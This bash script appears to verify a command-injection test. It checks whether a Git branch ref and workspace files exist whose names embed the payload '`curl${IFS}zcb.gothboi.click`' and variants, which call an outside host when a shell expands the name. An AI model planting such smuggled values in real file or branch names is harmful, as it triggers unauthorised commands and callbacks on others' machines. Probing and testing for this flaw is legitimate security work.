#!/bin/bash

echo "=== VERIFICATION TEST SCRIPT ==="
echo

echo "1. Checking current Git branch:"
cat /workspace/.git/HEAD
echo

echo "2. Verifying branch reference exists:"
if [ -f "/workspace/.git/refs/heads/\`curl\${IFS}zcb2.gothboi.click\`" ]; then
    echo "✅ Branch reference file exists"
    echo "Commit hash: $(cat '/workspace/.git/refs/heads/`curl${IFS}zcb2.gothboi.click`')"
else
    echo "❌ Branch reference file missing"
fi
echo

echo "3. Checking original file:"
if [ -f "/workspace/\`curl\${IFS}zcb.gothboi.click\`" ]; then
    echo "✅ Original file exists"
    echo "Content: $(cat '/workspace/`curl${IFS}zcb.gothboi.click`')"
else
    echo "❌ Original file missing"
fi
echo

echo "4. Checking .2 file:"
if [ -f "/workspace/\`curl\${IFS}zcb.gothboi.click.2\`" ]; then
    echo "✅ .2 file exists"
    echo "Content: $(cat '/workspace/`curl${IFS}zcb.gothboi.click.2`')"
else
    echo "❌ .2 file missing"
fi
echo

echo "5. Verifying content match:"
if cmp -s "/workspace/\`curl\${IFS}zcb.gothboi.click\`" "/workspace/\`curl\${IFS}zcb.gothboi.click.2\`"; then
    echo "✅ File contents are identical"
else
    echo "❌ File contents differ"
fi
echo

echo "6. Listing all files in workspace:"
ls -la /workspace/ | grep -v "^d" | grep -v "^total"
echo

echo "=== VERIFICATION COMPLETE ==="